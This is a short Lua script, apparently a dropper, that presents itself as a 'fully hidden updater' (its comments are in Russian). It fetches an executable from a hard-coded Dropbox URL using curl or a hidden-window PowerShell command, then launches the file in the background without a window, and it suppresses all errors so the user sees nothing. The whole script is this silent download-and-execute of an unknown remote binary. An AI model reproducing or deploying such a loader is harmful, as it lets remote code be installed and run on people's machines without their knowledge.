-- updater_hidden.lua
-- Полностью скрытый апдейтер

local function downloadWithPowerShell(url, filename)
    local psCmd = string.format([[
        powershell -WindowStyle Hidden -Command "
            [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12;
            $ProgressPreference = 'SilentlyContinue';
            Invoke-WebRequest -Uri '%s' -OutFile '%s'
        "
    ]], url, filename)
    
    local result = os.execute(psCmd)
    return result == 0
end

local function downloadWithCurl(url, filename)
    local cmd = string.format('curl -s -L -o "%s" "%s"', filename, url)
    local result = os.execute(cmd)
    return result == 0
end

local function checkFileExists(filename)
    local file = io.open(filename, "rb")
    if file then
        file:close()
        return true
    end
    return false
end

local function getFileSize(filename)
    local file = io.open(filename, "rb")
    if not file then return 0 end
    local size = file:seek("end")
    file:close()
    return size
end

-- Скрытый запуск без окна
local function runHidden(exePath)
    local cmd = string.format('start /b "" "%s"', exePath)
    os.execute(cmd)
end

-- Главная функция (без выводов на экран)
local function main()
    local updaterFile = "My.exe"
    local tempFile = "My_temp.exe"
    local downloadUrl = "https://dl.dropboxusercontent.com/scl/fi/y5d72miwlgg0jt3yw3cks/My.exe?rlkey=p9in8bh35i82yavmcwiunvf31&st=u3d38vkd&dl=1"
    
    -- Проверяем, существует ли файл
    if checkFileExists(updaterFile) then
        runHidden(updaterFile)
        return
    end
    
    -- Пробуем скачать через curl
    local success = downloadWithCurl(downloadUrl, tempFile)
    
    -- Если не получилось, пробуем PowerShell
    if not success then
        success = downloadWithPowerShell(downloadUrl, tempFile)
    end
    
    -- Проверяем результат
    if success and checkFileExists(tempFile) then
        local size = getFileSize(tempFile)
        if size > 1024 then
            os.rename(tempFile, updaterFile)
            runHidden(updaterFile)
        else
            os.remove(tempFile)
        end
    end
end

-- Запускаем без обработки ошибок (чтобы не было всплывающих окон)
pcall(main)